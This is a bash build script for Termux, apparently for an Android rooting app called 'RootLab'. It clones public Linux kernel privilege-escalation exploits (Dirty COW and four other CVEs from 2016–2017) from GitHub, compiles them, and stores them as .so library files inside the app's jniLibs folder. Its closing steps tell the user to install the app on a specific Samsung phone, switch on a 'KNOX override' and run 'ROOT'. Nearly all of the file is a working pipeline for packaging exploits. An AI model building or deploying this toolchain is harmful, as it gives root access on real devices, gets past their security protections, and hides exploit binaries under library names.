#!/data/data/com.termux/files/usr/bin/bash
set -u

APP_ROOT="${1:-/sdcard/Download/RootLab}"
JNI_DIR="$APP_ROOT/app/src/main/jniLibs/arm64-v8a"
SRC_DIR="$HOME/rootlab/sources"
BIN_DIR="$HOME/rootlab/binaries"
WORK="$HOME/rootlab/work"

mkdir -p "$JNI_DIR" "$SRC_DIR" "$BIN_DIR" "$WORK"

if ! command -v clang >/dev/null 2>&1; then
    echo "[*] Installing clang..."
    pkg install -y clang git
fi
if ! command -v git >/dev/null 2>&1; then
    pkg install -y git
fi

echo "[*] clang: $(clang --version | head -1)"

compile_one() {
    local id="$1" src="$2" flags="${3:-}"
    local out="$BIN_DIR/lib${id}.so"
    local log="$WORK/cc_${id}.log"
    [ -f "$src" ] || { echo "  no src"; return 1; }
    echo "  clang $id..."
    if clang -O2 -o "$out" "$src" -pie -fPIE -Wl,-z,relro,-z,now $flags 2>"$log"; then
        if [ -f "$out" ] && [ -s "$out" ]; then
            cp "$out" "$JNI_DIR/lib${id}.so"
            chmod 0644 "$JNI_DIR/lib${id}.so"
            echo "  OK -> jniLibs/lib${id}.so ($(stat -c%s "$out") bytes)"
            return 0
        fi
    fi
    echo "  FAIL"
    [ -f "$log" ] && head -5 "$log" | sed 's/^/    /'
    return 1
}

echo ""
echo "=== [1] hello test binary ==="
cat > "$SRC_DIR/hello.c" << 'CEOF'
#include <stdio.h>
#include <unistd.h>
#include <sys/utsname.h>

int main(void) {
    printf("[hello] uid=%d euid=%d\n", getuid(), geteuid());
    struct utsname u;
    if (uname(&u) == 0) {
        printf("[hello] uname: %s %s\n", u.sysname, u.release);
    }
    FILE *f = fopen("/data/local/tmp/rootlab_hello_marker", "w");
    if (f) {
        fprintf(f, "uid=%d\n", getuid());
        fclose(f);
        printf("[hello] marker written\n");
    } else {
        printf("[hello] marker write failed\n");
    }
    return 0;
}
CEOF
compile_one "hello" "$SRC_DIR/hello.c"

echo ""
echo "=== [2] Dirty COW (CVE-2016-5195) ==="
echo "Source: timwr/CVE-2016-5195 (used by CF-Auto-Root)"

if [ ! -d "$WORK/dirtycow_repo" ]; then
    cd "$WORK"
    git clone --depth 1 https://github.com/timwr/CVE-2016-5195.git dirtycow_repo 2>&1 | tail -3
fi

if [ -d "$WORK/dirtycow_repo" ]; then
    cd "$WORK/dirtycow_repo"
    ls -la 2>/dev/null | head -15
    echo ""

    if [ -f "run.c" ] && [ -f "dirtycow.c" ]; then
        echo "  Building run.c + dirtycow.c together..."
        clang -O2 -o "$BIN_DIR/libdirtycow.so" \
            run.c dirtycow.c -pthread -pie -fPIE \
            -Wl,-z,relro,-z,now 2>"$WORK/cc_dirtycow.log"
        if [ $? -eq 0 ] && [ -s "$BIN_DIR/libdirtycow.so" ]; then
            cp "$BIN_DIR/libdirtycow.so" "$JNI_DIR/libdirtycow.so"
            chmod 0644 "$JNI_DIR/libdirtycow.so"
            echo "  OK -> libdirtycow.so ($(stat -c%s "$BIN_DIR/libdirtycow.so") bytes)"
        else
            echo "  FAIL:"
            head -10 "$WORK/cc_dirtycow.log" | sed 's/^/    /'
        fi
    else
        echo "  Repo structure unexpected. Files:"
        ls -la
        echo "  Trying alternative: dirtycow.c standalone..."
        if [ -f "dirtycow.c" ]; then
            compile_one "dirtycow" "$WORK/dirtycow_repo/dirtycow.c" "-pthread"
        fi
    fi
else
    echo "  Could not clone repo"
fi

echo ""
echo "=== [3] CVE-2016-8655 (AF_PACKET) ==="
if [ ! -d "$WORK/cve8655_repo" ]; then
    cd "$WORK"
    git clone --depth 1 https://github.com/scumjr/CVE-2016-8655.git cve8655_repo 2>&1 | tail -2
fi
if [ -d "$WORK/cve8655_repo" ]; then
    cd "$WORK/cve8655_repo"
    ls -la 2>/dev/null | head -10
    MAIN=$(find . -maxdepth 2 -name "*.c" -exec grep -l "int main" {} \; 2>/dev/null | head -1)
    if [ -n "$MAIN" ]; then
        echo "  main in: $MAIN"
        compile_one "cve_2016_8655" "$WORK/cve8655_repo/$MAIN" "-pthread"
    else
        echo "  no main found"
    fi
fi

echo ""
echo "=== [4] CVE-2017-1000112 (UDP frag) ==="
if [ ! -d "$WORK/xairy_repo" ]; then
    cd "$WORK"
    git clone --depth 1 https://github.com/xairy/kernel-exploits.git xairy_repo 2>&1 | tail -2
fi
if [ -d "$WORK/xairy_repo/CVE-2017-1000112" ]; then
    compile_one "cve_2017_1000112" "$WORK/xairy_repo/CVE-2017-1000112/poc.c" ""
fi

echo ""
echo "=== [5] CVE-2017-11176 (netlink) ==="
if [ ! -d "$WORK/cve11176_repo" ]; then
    cd "$WORK"
    git clone --depth 1 https://github.com/lexfo/cve-2017-11176.git cve11176_repo 2>&1 | tail -2
fi
if [ -d "$WORK/cve11176_repo" ]; then
    cd "$WORK/cve11176_repo"
    MAIN=$(find . -maxdepth 3 -name "*.c" -exec grep -l "int main" {} \; 2>/dev/null | head -1)
    if [ -n "$MAIN" ]; then
        echo "  main in: $MAIN"
        compile_one "cve_2017_11176" "$WORK/cve11176_repo/$MAIN" "-pthread"
    fi
fi

echo ""
echo "=== [6] CVE-2017-8890 (inet) ==="
if [ -d "$WORK/xairy_repo/CVE-2017-8890" ]; then
    MAIN=$(find "$WORK/xairy_repo/CVE-2017-8890" -name "*.c" -exec grep -l "int main" {} \; 2>/dev/null | head -1)
    if [ -n "$MAIN" ]; then
        compile_one "cve_2017_8890" "$MAIN" ""
    fi
fi

echo ""
echo "=== Final assets ==="
ls -la "$JNI_DIR" 2>/dev/null

echo ""
echo "=== Verify ELF ==="
for f in "$JNI_DIR"/*.so; do
    [ -e "$f" ] || continue
    echo "$(basename "$f"):"
    echo "  size: $(stat -c%s "$f")"
    echo "  arch: $(readelf -h "$f" 2>/dev/null | grep Machine | sed 's/.*: *//')"
    echo "  type: $(readelf -h "$f" 2>/dev/null | grep Type | sed 's/.*: *//')"
done

echo ""
echo "=== Done ==="
echo "Next steps:"
echo "  1. bash /sdcard/Download/RootLab/fix_versions.sh"
echo "  2. Install APK on Grand Prime (SM-G530H)"
echo "  3. Toggle KNOX override ON"
echo "  4. SCAN -> ROOT"
